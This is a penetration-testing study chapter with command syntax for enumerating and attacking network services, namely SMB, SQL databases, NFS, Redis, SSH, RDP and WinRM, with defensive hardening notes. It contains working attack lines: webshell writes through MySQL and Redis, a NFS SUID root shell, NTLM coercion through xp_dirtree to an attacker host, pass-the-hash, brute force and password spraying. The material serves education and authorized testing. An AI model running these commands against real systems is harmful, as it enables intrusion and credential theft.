---
title: "Service & Protocol Attacks (FTP, SMB, DNS, Email, RDP & Databases)"
description: "First-principles protocol enumeration and attack playbook for FTP, SMB/NetBIOS, SNMP, SMTP/IMAP/POP3, RDP, WinRM, MSSQL, MySQL, PostgreSQL, and NFS—complete tool syntax, flag breakdowns, and defensive hardening."
chapter: 2
phase: "Service Attack Surface"
difficulty: "foundational"
order: 2
tags: ["enumeration", "smb", "ftp", "rdp", "smtp", "sql", "snmp", "netexec"]
relatedLinks:
  - label: "Active — HTB AD Walkthrough"
    href: "/labs/active/"
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
---

## Operational Triage Decision Tree

After port discovery finishes, triage open ports systematically by **likelihood of credential exposure, misconfiguration, and direct command execution**:

```text
Open Port Found
 ├── 21 (FTP)          ──> Anonymous login? Writable web root? Readable configs?
 ├── 22 (SSH)          ──> Banner/version, key reuse, auth methods, port forwarding
 ├── 25/110/143 (Mail) ──> VRFY/EXPN, open relay, mailbox credential reuse
 ├── 53 (DNS)          ──> AXFR, AD SRV records, internal zone leaks
 ├── 80/443/8080 (Web) ──> Tech stack, vhosts, APIs, auth bypass, upload, RCE
 ├── 139/445 (SMB)     ──> Null session, signing status, shares, GPP Groups.xml
 ├── 161 (SNMP/UDP)    ──> Community strings (public/private), process cmdlines
 ├── 1433/3306/5432    ──> Default creds, xp_cmdshell, FILE read/write, COPY PROGRAM
 ├── 2049 (NFS)        ──> showmount -e, no_root_squash, readable SSH/home dirs
 ├── 3389 (RDP)        ──> NLA status, encryption layer, PtH (Restricted Admin)
 └── 5985/5986 (WinRM) ──> Interactive PowerShell shell via evil-winrm
```

---

## 1. FTP (TCP 21)

FTP separates its **control channel** (`21/tcp`) from its **data channel** (`20/tcp` active or ephemeral high ports in passive mode) and sends both credentials and payloads in **cleartext** unless wrapped in FTPS (`990/tcp`).

```bash
# Check anonymous login, bounce attack, and system banner
nmap -sV -p 21 --script ftp-anon,ftp-bounce,ftp-syst <TARGET_IP>

# Interactive login & recursive download
ftp <TARGET_IP>          # user: anonymous / pass: anonymous
ftp> binary              # Prevents CRLF corruption of executables/archives
ftp> prompt off          # Disables per-file confirmation during mget
ftp> ls -la              # Shows hidden dotfiles (.htaccess, .env)
ftp> mget *

# Mirror entire readable FTP tree with wget
wget -r --no-parent --ftp-user=anonymous --ftp-password=anonymous ftp://<TARGET_IP>/
```

**High-value targets:** Web source code, `web.config`, `.zip`/`.bak` archives, SSH keys, or writable directories shared with HTTP (upload webshell → RCE).

**Defense:** Replace plain FTP with SFTP (`22/tcp`) or FTPS, disable anonymous read/write access, and isolate FTP directories from web roots.

---

## 2. SMB & NetBIOS (TCP 139 / 445)

SMB (`Server Message Block`) handles file/printer sharing, named pipes (`IPC$`, `svcctl`, `samr`, `lsarpc`), and Active Directory Group Policy delivery (`SYSVOL`, `NETLOGON`).

### Why SMB Signing Matters

SMB signing attaches a cryptographic signature to SMB packets so an attacker cannot modify or relay them in transit. Whether signing is required depends on OS version, SKU, and role — it is not simply "off on workstations, on for servers." As of current Microsoft defaults:

- **Windows 11 24H2 Enterprise, Pro, and Education:** SMB signing is required by default for both inbound and outbound connections.
- **Windows 11 24H2 Home:** signing is not required by default for either direction.
- **Windows Server 2025:** outbound SMB signing is required by default; inbound signing is not required by default.
- Older Windows client and server versions may have different defaults (historically signing was often enabled but not required on many systems).

When SMB signing is not required, an attacker who can coerce or intercept NTLM authentication can execute **NTLM Relay** attacks (`Responder` + `impacket-ntlmrelayx`). Always verify the actual `signing:True/False` and `signing_required` output rather than assuming a version's default; and note that SMB signing protects SMB specifically, not other relay targets such as LDAP or HTTP. Standalone hosts without a domain may still enforce signing locally for SMB; domain policy can override defaults.

### Complete SMB Enumeration Workflow (`NetExec`, `smbclient`, `enum4linux-ng`)

```bash
# 1. Unauthenticated triage (OS, domain, build, SMBv1, signing status)
nxc smb <TARGET_IP>

# 2. Null & Guest session share enumeration
nxc smb <TARGET_IP> -u '' -p '' --shares
nxc smb <TARGET_IP> -u 'guest' -p '' --shares

# 3. Authenticated enumeration (shares, users, groups, password policy, RID cycling)
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --shares
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --users
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --groups
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --pass-pol
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --rid-brute 10000

# 4. Automated spidering for sensitive files (config, password, kdbx, xml)
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' -M spider_plus --options DOWNLOAD_FLAG=True

# 5. All-in-one SMB/RPC/LDAP report (Samba/Windows)
enum4linux-ng -A <TARGET_IP>

# 6. Interactive share browsing & recursive download with smbclient
smbclient -L //<TARGET_IP> -N
smbclient //<TARGET_IP>/Replication -N -c 'recurse ON; prompt OFF; mget *'
smbclient //<TARGET_IP>/SYSVOL -U '<DOMAIN>/<USER>%<PASS>' -c 'recurse ON; prompt OFF; mget *'

# 7. Decrypt legacy Group Policy Preferences cpassword (MS14-025)
gpp-decrypt "<CPASSWORD_BASE64>"
```

**Why `gpp-decrypt` works:** Microsoft published the static 32-byte AES-256 key used to encrypt `cpassword` values inside `Groups.xml` on MSDN. Even though MS14-025 stopped new creation, legacy XML files left inside `SYSVOL` remain trivially decryptable.

**Defense:** Disable SMBv1, **require SMB signing** across servers and clients (check inbound and outbound separately, especially on Server 2025 and older clients), set `RestrictAnonymous = 1/2`, and audit `SYSVOL` for legacy GPP XML credentials.

---

## 3. SNMP (UDP 161)

SNMPv1 and v2c transmit plaintext **community strings** (`public` read-only, `private` read-write) with no cryptographic authentication. Readable MIB trees frequently leak **running process command lines containing plaintext passwords**, user lists, network tables, and installed software.

```bash
# 1. Brute-force community strings rapidly across a target list
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <TARGET_IP>

# 2. Walk targeted high-value OIDs
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.2.1.25.4.2.1.5   # hrSWRunParameters (process arguments)
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.4.1.77.1.2.25    # LanManager user accounts (Windows)
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.2.1.6.13.1.3     # Local listening TCP ports
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.2.1.1            # System info, OS, hostname, contact

# 3. Full human-readable dump (slow but thorough)
snmp-check <TARGET_IP> -c public
```

**Defense:** Migrate to SNMPv3 with `authPriv` (SHA-256 + AES), restrict UDP `161` to management VLANs only, and never pass secrets on process command lines.

---

## 4. Email Protocols (SMTP 25/465/587, POP3 110/995, IMAP 143/993)

SMTP (`VRFY`, `EXPN`, `RCPT TO`) often exposes valid employee usernames for targeted password spraying, while misconfigured relays enable phishing impersonation.

```bash
# Enumerate SMTP capabilities, open relay status, and users via Nmap
nmap -p 25,465,587 --script smtp-commands,smtp-open-relay,smtp-enum-users <TARGET_IP>

# Username enumeration with smtp-user-enum
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t <TARGET_IP>
smtp-user-enum -M RCPT -U users.txt -D corp.example -t <TARGET_IP>

# Read IMAP mailbox with recovered credentials
curl -k --url "imaps://<TARGET_IP>/INBOX" --user "<USER>:<PASS>" --request "EXAMINE INBOX"
curl -k --url "imaps://<TARGET_IP>/INBOX;UID=1" --user "<USER>:<PASS>"
```

**Defense:** Disable `VRFY`/`EXPN`, enforce authenticated TLS submission (`587`/`465`), deploy SPF/DKIM/DMARC, and alert on unexpected internal relay attempts.

---

## 5. RDP (TCP 3389) & WinRM (TCP 5985 / 5986)

- **RDP:** Graphical remote desktop. Check whether **Network Level Authentication (NLA)** is enforced (requires pre-authentication before creating a full RDP session, sharply reducing unauthenticated attack surface).
- **WinRM:** WS-Management over HTTP (`5985`) or HTTPS (`5986`). Standard administrative PowerShell remoting interface.

```bash
# RDP encryption, NLA, hostname & AD domain leak via NTLM info
nmap -p 3389 --script rdp-ntlm-info,rdp-enum-encryption <TARGET_IP>

# Interactive RDP login (clipboard + dynamic resolution)
xfreerdp3 /v:<TARGET_IP> /u:<USER> /p:'<PASS>' /d:<DOMAIN> +clipboard /dynamic-resolution

# Pass-the-Hash over RDP (requires Restricted Admin mode enabled on target)
xfreerdp3 /v:<TARGET_IP> /u:<USER> /pth:<NT_HASH> /d:<DOMAIN>

# Interactive WinRM shell (password or NTLM hash)
evil-winrm -i <TARGET_IP> -u '<USER>' -p '<PASS>'
evil-winrm -i <TARGET_IP> -u '<USER>' -H '<NT_HASH>'
# HTTPS WinRM with Kerberos ticket:
export KRB5CCNAME=user.ccache
evil-winrm -i dc01.corp.local -r corp.local -S
```

**Defense:** Require NLA on RDP, place RDP/WinRM behind jump hosts or VPN + MFA, enforce `Remote Desktop Users` and `Remote Management Users` least privilege, and monitor Event ID `4624` (`Logon Type 10` = RDP, `Logon Type 3` = WinRM).

---

## 6. SQL Databases (MSSQL 1433, MySQL 3306, PostgreSQL 5432)

Databases bridge application/credential access directly into **OS command execution**, **file read/write**, or **outbound NTLM hash coercion**.

### MSSQL (TCP 1433)

```bash
# Authenticate using Windows (domain/local) or SQL auth
impacket-mssqlclient <DOMAIN>/<USER>:'<PASS>'@<TARGET_IP> -windows-auth
impacket-mssqlclient sa:'<PASS>'@<TARGET_IP>

# Inside mssqlclient shell:
SQL> enum_impersonate          # Check EXECUTE AS LOGIN impersonation chains
SQL> enum_links                # Discover linked SQL servers (lateral movement!)
SQL> enable_xp_cmdshell        # Requires sysadmin
SQL> xp_cmdshell whoami

# Coerce outbound SMB auth -> capture service account Net-NTLMv2 in Responder
SQL> xp_dirtree '\\<ATTACKER_IP>\share'
```

### MySQL (TCP 3306) & PostgreSQL (TCP 5432)

```bash
# MySQL: check file read/write privileges
mysql -h <TARGET_IP> -u root -p -e "SHOW VARIABLES LIKE 'secure_file_priv';"
mysql -h <TARGET_IP> -u root -p -e "SELECT LOAD_FILE('/etc/passwd');"
mysql -h <TARGET_IP> -u root -p -e "SELECT '<?php system(\$_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/s.php';"

# PostgreSQL: OS command execution (requires superuser or pg_execute_server_program)
psql -h <TARGET_IP> -U postgres
postgres=# CREATE TABLE cmd_exec(cmd_output text);
postgres=# COPY cmd_exec FROM PROGRAM 'id';
postgres=# SELECT * FROM cmd_exec;
```

**Defense:** Run DB services under low-privileged accounts (gMSA for MSSQL), keep `xp_cmdshell` disabled, restrict `secure_file_priv`, bind DB ports only to internal app subnets, and block outbound SMB (`445/tcp`) from database servers.

---

## 7. NFS (TCP/UDP 2049)

Network File System (`NFS`) exports directories to remote hosts. If an export enables **`no_root_squash`**, a remote `root` user can write a root-owned `SUID` binary onto the mounted share and execute it locally on the target as `root`.

```bash
# Enumerate exported shares and allowed client CIDRs
showmount -e <TARGET_IP>

# Mount share locally
sudo mkdir -p /mnt/nfs
sudo mount -t nfs -o nolock <TARGET_IP>:/export /mnt/nfs

# If no_root_squash is active (from attacker root):
cp /bin/bash /mnt/nfs/rootshell && sudo chmod +s /mnt/nfs/rootshell
# On target (unprivileged): /export/rootshell -p
```

**Defense:** Enforce `root_squash` on all exports, restrict client access to explicit IPs (not `*`), and prefer NFSv4 with Kerberos (`sec=krb5p`).

---

## 8. Mechanics, Limits & Defensive Telemetry

### FTP
FTP's data connection differs by mode: **active** mode has the server connect back to a client-specified port (often blocked by client firewalls/NAT), while **passive** mode has the client connect to a server-advertised high port. The classic FTP bounce arises when the server permits `PORT` commands to arbitrary hosts (disabled in modern servers but worth testing in labs). FTP credentials, commands, and data are cleartext unless TLS is used; FTPS has explicit (AUTH TLS on port 21) and implicit (port 990) variants. Anonymous access should be verified read-only/write separately, and writable directories only matter if reachable by another service or user. FTP logs (commands, usernames, source IP) are often the primary detection source.

### SMB and NTLM Relay
SMBv1 is legacy and should be disabled; SMB2/3 supports signing and encryption, and dialect negotiation determines available features. Null sessions and guest access are restricted by modern Windows defaults (`RestrictAnonymous`, `Guest` disabled), so apparent failures may reflect policy rather than network blockage. SMB signing status reported by tools (`signing:True` vs `signing_required:True`) is not the same thing: a server may support signing without requiring it. Relay success also depends on the target accepting NTLM, the relayed identity's privileges, and whether SMB signing/EPA is required. SYSVOL `Groups.xml` `cpassword` values use a published static AES key; MS14-025 prevented creation via GPP but did not remove existing files, and they may still exist in legacy domains. SMB traffic can also be coerced via other services (`xp_dirtree`, printer coercion, etc.), so outbound SMB controls are important.

### SNMP, Email, Remote Access, and Databases
- **SNMP:** v1/v2c community strings are cleartext and act as shared passwords; restrict OIDs and allowed managers. v3 `authPriv` provides authentication and encryption, but misconfigured v3 users with weak auth/priv passwords remain testable. MIB data depends on device/vendor; command-line leakage is common on Windows/Linux hosts.
- **SMTP/POP3/IMAP:** `VRFY`/`EXPN` and `RCPT` responses vary by server and are often disabled; username enumeration results are probabilistic. Open relay tests should use only your own test addresses and respect authorization. STARTTLS/implicit TLS and SPF/DKIM/DMARC are separate from mailbox authentication; IMAP/POP credentials may work over cleartext or TLS depending on server policy.
- **RDP/WinRM:** NLA uses CredSSP, which performs authentication before session creation and can expose NTLM information during negotiation (`rdp-ntlm-info`). Pass-the-hash over RDP requires Restricted Admin mode on the target (`DisableRestrictedAdmin = 0`), and Restricted Admin itself changes credential exposure on the target. WinRM authentication and authorization depend on listeners, service configuration, and Group Policy (Allow/Deny); `evil-winrm` is convenient but generates PowerShell/WinRM logs and AMSI visibility. Logon Type 10 (RemoteInteractive) and 3 (Network) help distinguish RDP from SMB/WinRM, but types can vary by protocol path.
- **MSSQL:** Windows authentication uses the login's token; `EXECUTE AS` impersonation requires the right permission. `xp_cmdshell` must be enabled and requires sysadmin (or equivalent); linked servers can forward authentication (including to other SQL instances) depending on link login mappings and impersonation settings. `xp_dirtree`/UNC paths generate outbound SMB authentication from the SQL service account, enabling Net-NTLMv2 capture when egress allows it. SQL Server error/log and process telemetry can reveal these actions.
- **MySQL/PostgreSQL:** MySQL `LOAD_FILE`/`INTO OUTFILE` require `FILE` privilege and `secure_file_priv` constraints; writing a webshell additionally requires a webroot path and execution permissions. PostgreSQL `COPY ... FROM PROGRAM` requires superuser or membership in `pg_execute_server_program` (and `COPY TO/FROM` file requires `pg_read_server_files`/`pg_write_server_files` on modern versions). Default `postgres` superuser access is a configuration failure, not a protocol flaw.
- **NFS:** NFSv3 commonly uses `AUTH_SYS`/UID mapping, so client-supplied UIDs are trusted according to export rules; `root_squash` maps UID 0 to `nobody`, while `no_root_squash` preserves root ownership on exported files. NFSv4 with Kerberos (`sec=krb5/krb5i/krb5p`) changes the trust model. Export restrictions by IP can be spoofed or bypassed on flat networks; firewall and strong authentication matter.

### Defensive Telemetry
Protocol logs are protocol-specific: FTP command logs, SMB access/audit logs and `4624`/`5140` events, SNMP device logs, mail server logs, RDP/WinRM operational logs, and database audit/error logs. Watch for credential stuffing/spraying patterns, unusual service-account logons, outbound SMB from database/web servers, new database logins from unexpected hosts, and configuration changes enabling risky features (`xp_cmdshell`, `COPY PROGRAM` use, anonymous FTP). Correlation with network flow and endpoint process telemetry catches post-exploitation even when protocol logs are sparse.

---

## 9. SSH, Telnet, VNC, X11 & Legacy Remote Protocols

### SSH (TCP 22)

SSH is encrypted and authenticated, so enumeration focuses on **protocol posture, exposed authentication methods, weak credentials/keys, and forwarding capabilities** rather than cleartext inspection. The handshake reveals banner/version and supported algorithms before authentication.

```bash
# Banner, host keys, KEX/cipher/MAC algorithms, and auth methods
nmap -p22 -sV --script ssh2-enum-algos,ssh-hostkey,ssh-auth-methods <TARGET_IP>
ssh-keyscan -T 5 -p 22 <TARGET_IP>
ssh-audit <TARGET_IP>
ssh -vvv -o PreferredAuthentications=none -o PubkeyAuthentication=no <USER>@<TARGET_IP>

# Authorized password testing (respect lockout/rate limits)
hydra -L users.txt -P passwords.txt -f -t 4 ssh://<TARGET_IP>

# Authenticate with a recovered private key or password
chmod 600 id_rsa
ssh -i id_rsa -p 22 <USER>@<TARGET_IP>
ssh -o StrictHostKeyChecking=accept-new <USER>@<TARGET_IP>

# Local/remote/dynamic forwarding and jump hosts
ssh -N -L 127.0.0.1:8443:10.10.10.5:443 <USER>@<TARGET_IP>
ssh -N -R 127.0.0.1:9001:127.0.0.1:9001 <USER>@<TARGET_IP>
ssh -N -D 127.0.0.1:1080 <USER>@<TARGET_IP>
ssh -J <USER>@<PIVOT>:22 <USER>@<INTERNAL_HOST>
```

Key checks: **private key permissions**, reused keys across hosts, `authorized_keys` entries, `~/.ssh/config` `ProxyCommand`/`LocalForward` directives, SSH agent forwarding (`SSH_AUTH_SOCK`), and server configuration weaknesses such as password authentication enabled, root login permitted, old ciphers/KEX, or `PermitUserEnvironment`. Old OpenSSH versions may be vulnerable to user enumeration (`CVE-2018-15473`) or other CVEs; correlate banner with `searchsploit openssh <version>` but verify patches via banner alone is unreliable because distros backport fixes. Never treat a banner version as definitive proof of vulnerability.

**Post-access:** recover `~/.ssh/id_*`, `authorized_keys`, config files, `known_hosts`, and possibly agent sockets. On a compromised host, a readable SSH agent can be abused to authenticate to other hosts without extracting the private key; on Linux, inspect `SSH_AUTH_SOCK` and environment variables. This is why agent forwarding should be avoided or restricted.

### Telnet, Rlogin, VNC & X11

```bash
# Telnet banner and option negotiation; brute force only in authorized labs
nmap -p23 -sV --script telnet-encryption,telnet-ntlm-info <TARGET_IP>
hydra -l root -P passwords.txt -f telnet://<TARGET_IP>

# VNC: protocol version, authentication types, and known auth bypass checks
nmap -p5900-5910 -sV --script vnc-info,realvnc-auth-bypass <TARGET_IP>
vncviewer <TARGET_IP>:5900

# X11: check whether the display accepts unauthenticated clients
nmap -p6000-6010 -sV --script x11-access <TARGET_IP>
DISPLAY=<TARGET_IP>:0 xdpyinfo 2>/dev/null | head
DISPLAY=<TARGET_IP>:0 xwd -root -silent | convert xwd:- screenshot.png 2>/dev/null || true
```

Open X11 (`6000/tcp`) often allows keystroke capture, screen capture, and clipboard access. VNC may have no authentication or a weak password; some legacy RealVNC builds allow authentication bypass. Treat these protocols as high-risk and recommend disabling them, tunneling over SSH, or replacing with modern remote access behind MFA/VPN.

---

## 10. RPC, LDAP, Kerberos and Windows Management Interfaces

These protocols are covered in depth in Chapter 09 for Active Directory; this section provides the **service-level** recall needed during host triage.

| Port | Protocol | Typical Enumeration / Access |
|---|---|---|
| 135/tcp | MSRPC endpoint mapper | `impacket-rpcdump <IP>`, `nmap --script msrpc-enum`, `rpcclient -U "" -N` |
| 139/445 | NetBIOS/SMB | `nxc smb`, `smbclient`, `enum4linux-ng`, `smbmap`, `impacket-*` |
| 389/636 | LDAP/LDAPS | `ldapsearch`, `ldapwhoami`, `nxc ldap`, `ldapdomaindump` |
| 88 | Kerberos | `kerbrute`, `impacket-GetNPUsers`, `impacket-GetUserSPNs`, `kinit` |
| 464 | Kerberos password change | `kpasswd`; watch for password-change abuse during AD attacks |
| 3268/3269 | Global Catalog LDAP/GC | LDAP searches across forest domains |
| 5985/5986 | WinRM HTTP/HTTPS | `evil-winrm`, `nxc winrm`, `Invoke-Command` |
| 3389 | RDP | `xfreerdp3`, `nmap rdp-*`, RDP session hijack/restricted admin |
| 9389 | AD Web Services | `nmap`, Windows `Get-AD*` when reachable |
| 5722 | DFS-R | Windows DFS replication (rarely exposed) |

### RPC & LDAP Quick Checks

```bash
# Null/guest RPC session checks
rpcclient -U "" -N <TARGET_IP> -c "enumdomusers; enumdomgroups; querydominfo; getdompwinfo"
impacket-rpcdump <DOMAIN>/<USER>:<PASS>@<TARGET_IP>
impacket-samrdump <DOMAIN>/<USER>:<PASS>@<TARGET_IP>

# Anonymous LDAP rootDSE and naming contexts
ldapsearch -x -H ldap://<TARGET_IP> -s base "(objectClass=*)" namingContexts defaultNamingContext dnsHostName
nmap -p389 --script ldap-rootdse,ldap-search <TARGET_IP>

# LDAP simple bind smoke test (avoid sending credentials over plaintext if possible)
ldapwhoami -x -H ldap://<TARGET_IP> -D "<USER>@<DOMAIN>" -w '<PASS>'
ldapsearch -x -H ldap://<TARGET_IP> -D "<USER>@<DOMAIN>" -w '<PASS>' -b "DC=corp,DC=local" "(objectClass=user)" sAMAccountName
```

### WinRM & PowerShell Remoting

```bash
# Linux clients
evil-winrm -i <TARGET_IP> -u '<USER>' -p '<PASS>'
evil-winrm -i <TARGET_IP> -u '<USER>' -H '<NT_HASH>'
evil-winrm -i <TARGET_IP> -u '<USER>' -p '<PASS>' -s /path/to/scripts -e /path/to/executables
nxc winrm <TARGET_IP> -u '<USER>' -p '<PASS>' -X 'whoami /all'

# Windows PowerShell (from a domain-joined or configured host)
$cred = Get-Credential
New-PSSession -ComputerName <TARGET> -Credential $cred -Authentication Negotiate
Invoke-Command -ComputerName <TARGET> -Credential $cred -ScriptBlock { whoami; hostname }
Enter-PSSession -ComputerName <TARGET> -Credential $cred
winrs -r:<TARGET> -u:<DOMAIN>\<USER> -p:<PASS> "cmd /c whoami"
```

WinRM requires the user or group to be authorized in `Session Configurations` (`Microsoft.PowerShell` ACLs) or be a local administrator, depending on listener configuration. Authentication can use NTLM, Kerberos, or CredSSP (avoid CredSSP delegation unless required because it forwards credentials). Event ID `4624` Logon Type 3 and PowerShell operational/script-block logs often record remote execution.

---

## 11. Database & Data Store Deep Dive

### MSSQL: Privilege Escalation and Lateral Movement

```sql
-- Inside impacket-mssqlclient (or SQL client)
SELECT @@version, SYSTEM_USER, DB_NAME(), IS_SRVROLEMEMBER('sysadmin');
SELECT name, is_disabled FROM sys.server_principals;
SELECT pr.name, pe.state_desc, pe.permission_name
FROM sys.server_principals pr
JOIN sys.server_permissions pe ON pr.principal_id = pe.grantee_principal_id;

-- Check impersonation rights
SELECT DISTINCT b.name AS grantee, a.name AS target
FROM sys.server_permissions p
JOIN sys.server_principals a ON p.major_id = a.principal_id
JOIN sys.server_principals b ON p.grantee_principal_id = b.principal_id
WHERE p.permission_name = 'IMPERSONATE';

EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
REVERT;

-- Linked servers
EXEC sp_linkedservers;
EXEC sp_helplinkedsrvlogin;
SELECT * FROM OPENQUERY([LINKED_SRV], 'SELECT @@version');
EXEC ('EXEC xp_cmdshell ''whoami''') AT [LINKED_SRV];

-- Enable and use xp_cmdshell (SYSTEM context depending on service account)
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

MSSQL features frequently abused for lateral movement or credential capture:

- **`xp_cmdshell`** runs OS commands as the SQL Server service account; modern sysadmin checks and policy may restrict it.
- **`xp_dirtree` / `xp_fileexist` / `xp_subdirs`** trigger outbound SMB requests to attacker-controlled UNC paths, leaking Net-NTLMv2 hashes if egress is allowed.
- **`EXECUTE AS`** impersonation can escalate if a high-privileged login is impersonatable.
- **Linked servers** can bridge to another SQL instance with different logins, sometimes `sa` or Windows auth.
- **CLR assemblies** (`sp_configure 'clr enabled'`) can load custom .NET code for command execution when sysadmin.
- **SQL Agent jobs** can execute OS commands or PowerShell when the service is enabled.

**Tooling:** `impacket-mssqlclient`, `PowerUpSQL` (`Get-SQLInstanceDomain`, `Get-SQLAccess`, `Get-SQLQuery`), `sqsh`/`mssql-cli`, and Metasploit `auxiliary/scanner/mssql/mssql_login` / `exploit/windows/mssql/mssql_payload_x64`. Use `nmap -p1433 --script ms-sql-info,ms-sql-ntlm-info,ms-sql-empty-password,ms-sql-brute` for discovery in authorized scopes.

### MySQL / MariaDB

```bash
mysql -h <TARGET_IP> -u root -p --protocol=TCP
# Inside mysql:
SELECT VERSION(), USER(), CURRENT_USER();
SHOW GRANTS;
SELECT user, host, plugin FROM mysql.user;
SHOW VARIABLES LIKE 'secure_file_priv';
SHOW VARIABLES LIKE 'local_infile';

# File read/write when FILE privilege and secure_file_priv allow
SELECT LOAD_FILE('/etc/passwd');
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/s.php';

# General log to webroot (requires SUPER/FILE and restart-free logging)
SET GLOBAL general_log = 'ON';
SET GLOBAL general_log_file = '/var/www/html/general.log';
SELECT '<?php system($_GET["cmd"]); ?>';
SET GLOBAL general_log = 'OFF';
```

MySQL privilege escalation may involve `FILE` privilege to write cron jobs/authorized_keys/web shells, `SUPER`/`SYSTEM_USER` to change global settings, UDF execution via `lib_mysqludf_sys` when plugin directories are writable, or reading credentials from configuration files (`/etc/mysql/`, app `.env`). Modern MySQL defaults often set `secure_file_priv` to a restricted directory or `NULL`, blocking broad file writes. Always verify exact version/settings before claiming exploitation.

### PostgreSQL

```bash
psql "host=<TARGET_IP> user=postgres dbname=postgres"
# Inside psql:
\du
SELECT version(), current_user, session_user;
\dn+
\l
SELECT usename, passwd FROM pg_shadow;
SHOW data_directory;
SHOW config_file;

-- Command execution when superuser or membership in pg_execute_server_program
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;

-- Read files with pg_read_server_files / superuser
SELECT pg_read_file('/etc/passwd');
SELECT pg_ls_dir('/var/www/html');
```

PostgreSQL authentication may be `trust` in lab/dockerized environments (any supplied username accepted), `md5`, `scram-sha-256`, or certificate-based. Check `pg_hba.conf` exposure and database roles. `COPY ... FROM PROGRAM` is a documented superuser capability, not a bug by itself; escalation relies on obtaining a superuser or program-execution role. `dblink`/`postgres_fdw` can provide lateral movement between databases.

### Oracle, Redis, MongoDB, Elasticsearch & Other Data Stores

```bash
# Oracle TNS (1521): listener info and default credential checks
nmap -p1521 -sV --script oracle-tns-version,oracle-sid-brute <TARGET_IP>
odat all -s <TARGET_IP> -p 1521
sqlplus <USER>/<PASS>@<TARGET_IP>:1521/<SID>

# Redis (6379): unauthenticated or weak-password access; protected-mode/version dependent
redis-cli -h <TARGET_IP> -p 6379
INFO
CONFIG GET dir
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET x "<?php system($_GET['cmd']); ?>"
SAVE
# SSH key write (only when Redis runs as root/owns .ssh)
CONFIG SET dir /root/.ssh
CONFIG SET dbfilename authorized_keys
SET x "ssh-ed25519 AAAA... attacker@test"
SAVE

# MongoDB (27017)
mongosh "mongodb://<TARGET_IP>:27017" --quiet
show dbs
use admin
db.getCollectionNames()
db.system.users.find()

# Elasticsearch (9200) unauthenticated discovery
curl -s http://<TARGET_IP>:9200/
curl -s http://<TARGET_IP>:9200/_cat/indices?v
curl -s http://<TARGET_IP>:9200/_cat/plugins
curl -s http://<TARGET_IP>:9200/_nodes?pretty | head -80
```

### Other Exposed Services Worth Checking

| Service / Port | Quick Check | High-Value Finding |
|---|---|---|
| **rsync 873** | `rsync -av --list-only rsync://<IP>/` | Anonymous writable modules; read/write files on host |
| **IPMI UDP 623** | `nmap -sU -p623 --script ipmi-version <IP>`; `ipmitool -I lanplus -H <IP> -U ADMIN -P <PASS> chassis status` | Default credentials, cleartext RAKP HMAC (CVE-2013-4786), BMC control |
| **Docker API 2375/2376** | `curl -s http://<IP>:2375/version`; `/containers/json` | Unauthenticated container lifecycle → host file access via bind mounts |
| **Kubernetes API 6443/10250** | `curl -sk https://<IP>:6443/version`; `curl -sk https://<IP>:10250/healthz` | Anonymous auth, exposed kubelet exec/logs/run |
| **Jenkins 8080/50000** | `curl -s http://<IP>:8080/login`; check `/script` access | Anonymous script console, stored credentials, agent-to-controller |
| **Tomcat/AJP 8080/8009** | `nmap -p8009 --script ajp-* <IP>`; try manager paths | Default manager credentials, AJP file read (Ghostcat CVE-2020-1938) |
| **Memcached 11211** | `printf 'stats\r\n' | nc <IP> 11211` | Unauthenticated cache data, credentials/session tokens, UDP amplification |
| **NTP UDP 123** | `nmap -sU -p123 --script ntp-info,ntp-monlist <IP>` | Amplification, topology/time info |
| **SIP 5060** | `nmap -sU -p5060 --script sip-methods,sip-enum-users <IP>` | User enumeration, open relay, weak extension credentials |
| **SMTP/IMAP/POP3** | `swaks --to user@example.test --server <IP>`; `openssl s_client -connect <IP>:993` | Open relay, cleartext auth, mailbox credential reuse |
| **LDAP 389/636** | `ldapsearch -x -H ldap://<IP> -s base` | Anonymous bind, directory data exposure |
| **VPN / IKE 500/4500** | `ike-scan <IP>`; vendor-specific scanners | Aggressive-mode PSK hash capture (legacy), default group names |
| **Printer/IPP 631/9100** | `curl http://<IP>:631/printers/`; `nmap -p9100` | Default admin, job capture, file exposure |

**Important:** Many DevOps services (Docker, Kubernetes, Jenkins, Redis, MongoDB) are designed for trusted networks and have no authentication by default, but exposure varies by version and configuration. Always verify response content and avoid destructive API calls (do not stop containers, delete indexes, or trigger rebuilds). Report the misconfiguration and minimal proof.

### Brute-Force & Password Spraying Safety

Before any credential attack, retrieve and understand the password policy:

```bash
# NetExec/RPC: lockout threshold, duration, observation window, min length
nxc smb <DC_IP> -u '<USER>' -p '<PASS>' --pass-pol
rpcclient -U "<USER>%<PASS>" <DC_IP> -c "getdompwinfo"
# LDAP equivalent (authenticated)
ldapsearch -x -H ldap://<DC_IP> -D '<USER>@<DOMAIN>' -w '<PASS>' -b "DC=corp,DC=local" \
  "(objectClass=domainDNS)" lockoutThreshold lockoutDuration lockoutObservationWindow minPwdLength
```

Keep total failed attempts per account below the lockout threshold, account for the observation window, and prefer **password spraying** (one or a small number of common passwords across many accounts) over classic brute force against a single account. Test service accounts only if explicitly approved; repeated failures can trigger alerts, account disablement, or operational outages.

```bash
# Single-password spray across users (NTLM/SMB); add --continue-on-success to find all matches
nxc smb targets.txt -u users.txt -p 'Spring2026!' --continue-on-success

# Kerberos pre-auth spray (no NTLM; still generates 4771/4625 telemetry)
